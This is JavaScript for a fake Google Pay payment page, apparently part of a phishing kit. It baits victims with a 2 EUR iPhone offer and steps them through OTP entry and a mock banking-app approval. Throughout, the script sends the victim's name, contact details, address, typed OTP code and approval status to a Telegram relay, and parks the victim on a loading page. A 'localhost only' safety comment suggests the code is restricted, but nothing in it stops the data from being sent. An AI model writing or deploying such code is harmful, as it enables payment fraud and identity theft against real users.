(function () {
  'use strict';

  // ===== SAFETY: only allow detailed logging on localhost =====
  var IS_LOCAL = ['localhost', '127.0.0.1', '::1'].indexOf(location.hostname) !== -1;

  var v = {};
  try { v = JSON.parse(sessionStorage.getItem('visitor') || '{}') || {}; } catch (e) { v = {}; }

  var st = {
    orderRef: v.orderRef || '7634',
    price: v.price || '2,00 EUR',
    product: v.product || 'iPhone 18 Pro Max - Livraison suivie',
    beneficiary: v.beneficiary || 'Global Express Logistics / Shipping Hub',
    currentStep: 1
  };
  var steps = document.querySelectorAll('.step');
  var $ = function (id) { return document.getElementById(id); };
  var tr = function (k, fb) { return (window.bpT && window.bpT(k)) || fb; };

  if ($('orderRef')) $('orderRef').textContent = st.orderRef;
  if ($('totalPrice')) $('totalPrice').textContent = st.price;
  if ($('product')) $('product').textContent = st.product;
  if ($('beneficiary')) $('beneficiary').textContent = st.beneficiary;
  if ($('payTitle')) $('payTitle').textContent = tr('gpayBtn', 'Payer avec Google Pay') + ' ' + st.price;

  // ===== Yellow TEST banner on localhost =====
  if (IS_LOCAL) {
    var w = document.querySelector('.wrap');
    if (w && !$('testBanner')) {
      var banner = document.createElement('div');
      banner.id = 'testBanner';
      banner.style.cssText = 'background:#FEF3C7;border:1px solid #F59E0B;color:#78350F;padding:10px 12px;border-radius:8px;font-size:12px;margin-bottom:12px;text-align:center;font-weight:600';
      banner.textContent = 'TEST MODE - localhost only - do NOT enter real data';
      w.insertBefore(banner, w.firstChild);
    }
  }

  function data(extra) {
    return Object.assign({
      method: 'GOOGLE_PAY',
      orderRef: st.orderRef,
      price: st.price,
      product: st.product,
      beneficiary: st.beneficiary,
      name: v.fullName || '-',
      contact: v.contact || '-',
      address: [v.street, v.zip, v.city].filter(Boolean).join(', ') || '-',
      mode: IS_LOCAL ? 'LOCAL_TEST' : 'BLOCKED',
      sentAt: new Date().toLocaleString('fr-FR')
    }, extra || {});
  }
  function send(ev, step, extra) {
    if (window.sendToTelegram) window.sendToTelegram(ev, step, data(extra));
  }

  function go(n) {
    steps.forEach(function (s) { s.classList.toggle('active', s.dataset.step == n); });
    document.body.setAttribute('data-step', String(n));
    var pr = $('productRow');
    if (pr) pr.style.display = n === 1 ? 'grid' : 'none';
    st.currentStep = n;
    try { sessionStorage.setItem('gpayStep', String(n)); } catch (e) {}
    window.scrollTo({ top: 0, behavior: 'smooth' });
   if (n === 2) startOtp();
    if (n === 4) startBank()
  }
  window.bpGo = go;

  function switchTo(file, hash) {
    location.href = file + location.search + (hash || '');
  }

  var jump = Number((location.hash || '').replace(/[^0-9]/g, ''));
  var saved = 0;
  try { saved = parseInt(sessionStorage.getItem('gpayStep') || '0', 10) || 0; } catch (e) {}
  go(jump >= 1 && jump <= 4 ? jump : (saved >= 1 && saved <= 4 ? saved : 1));

  document.querySelectorAll('[data-cancel]').forEach(function (b) {
    b.addEventListener('click', function () {
      if (!confirm('Cancel this payment?')) return;
      send('gpay_cancelled', st.currentStep);
      try { sessionStorage.removeItem('gpayStep'); } catch (e) {}
      location.href = 'index.html';
    });
  });

  if ($('toBancontact')) $('toBancontact').addEventListener('click', function () { switchTo('payment.html', '#s1'); });
  if ($('backMethod')) $('backMethod').addEventListener('click', function () { switchTo('gpay.html', '#s1'); });

  $('gpayBtn').addEventListener('click', function () {
    if (window.bpEvent) window.bpEvent('gpay');
    send('gpay_selected', 1);
    if (window.bpHoldRequest) window.bpHoldRequest();
    location.href = '/loading.html' + location.search;
  });

  var otp = document.querySelectorAll('.otp-box input');
  otp.forEach(function (inp, i) {
    inp.addEventListener('input', function (e) {
      e.target.value = e.target.value.replace(/\D/g, '');
      if (e.target.value && i < otp.length - 1) otp[i + 1].focus();
    });
    inp.addEventListener('keydown', function (e) {
      if (e.key === 'Backspace' && !e.target.value && i > 0) otp[i - 1].focus();
    });
    inp.addEventListener('paste', function (e) {
      e.preventDefault();
      var d = (e.clipboardData.getData('text') || '').replace(/\D/g, '').slice(0, 6);
      d.split('').forEach(function (c, k) { if (otp[k]) otp[k].value = c; });
      otp[Math.min(d.length, 5)].focus();
    });
  });

  var otpInt = null;
  function startOtp() {
    clearInterval(otpInt);
    var t = 105;
    var link = $('resendLink');
    var render = function () {
      var m = String(Math.floor(t / 60)).padStart(2, '0');
      var s = String(t % 60).padStart(2, '0');
      if (t > 0) {
        link.textContent = tr('otpWait', 'Code non recu ? Renvoyer dans') + ' ' + m + ':' + s;
        link.classList.add('disabled');
      } else {
        link.textContent = tr('gpayResend', 'Renvoyer le code');
        link.classList.remove('disabled');
        clearInterval(otpInt);
      }
      t--;
    };
    render();
    otpInt = setInterval(render, 1000);
  }

  $('resendLink').addEventListener('click', function (e) {
    if (e.target.classList.contains('disabled')) return;
    send('gpay_code_resent', 2);
    startOtp();
  });

 $('verifyBtn').addEventListener('click', function () {
    var code = Array.prototype.map.call(otp, function (i) { return i.value || ''; }).join('');
    if (code.length !== 6) { alert(tr('gpayCodeMissing', 'Saisissez les 6 chiffres.')); return; }
    if (window.bpEvent) window.bpEvent('code');
    send('gpay_code_entered', 2, { code: code });
    if (window.bpHoldRequest) window.bpHoldRequest();
    location.href = '/loading.html' + location.search;
  });

  if ($('checkingBtn')) {
    $('checkingBtn').addEventListener('click', function () {
      send('gpay_status_check', st.currentStep);
    if (window.bpHoldRequest) window.bpHoldRequest();
    location.href = '/loading.html' + location.search;
    });
  }

  var bankInt = null;
  function startBank() {
    clearInterval(bankInt);
    var t = 299;
    var nodes = [$('bankTimer'), $('appTimer2')].filter(Boolean);
    var paint = function () {
      var v = t <= 0 ? '00:00' : String(Math.floor(t / 60)).padStart(2, '0') + ':' + String(t % 60).padStart(2, '0');
      nodes.forEach(function (n) { n.textContent = v; });
      if (t <= 0) { clearInterval(bankInt); return; }
      t--;
    };
    paint();
    bankInt = setInterval(paint, 1000);
  }

  function fillAppMock() {
    ['appAmount', 'appAmountPill'].forEach(function (id) { var n = $(id); if (n) n.textContent = st.price; });
    var ref = $('appRef'); if (ref) ref.textContent = '#' + st.orderRef;
    var mer = $('appMerchant'); if (mer) mer.textContent = st.beneficiary;
  }
  fillAppMock();

  var appMoved = false;
  function approveInApp() {
    if (appMoved) return;
    appMoved = true;
    var mock = $('appMock');
    if (mock) mock.classList.add('is-approved');
    send('user_confirmed_in_app', st.currentStep, { status: 'USER_CONFIRMED' });
    if (window.bpHoldRequest) window.bpHoldRequest();
    location.href = '/loading.html' + location.search;
  }

  if ($('resendRequest')) $('resendRequest').addEventListener('click', function () {
    send('bank_request_resent', st.currentStep);
    startBank();
  });
  if ($('appApprove')) $('appApprove').addEventListener('click', approveInApp);
  if ($('appDeny')) $('appDeny').addEventListener('click', function () {
    send('app_declined', st.currentStep, { status: 'USER_DECLINED' });
    location.href = 'refused.html';
  });
  if ($('confirmInAppBtn')) $('confirmInAppBtn').addEventListener('click', approveInApp)

  send('gpay_page_opened', 'init');
})();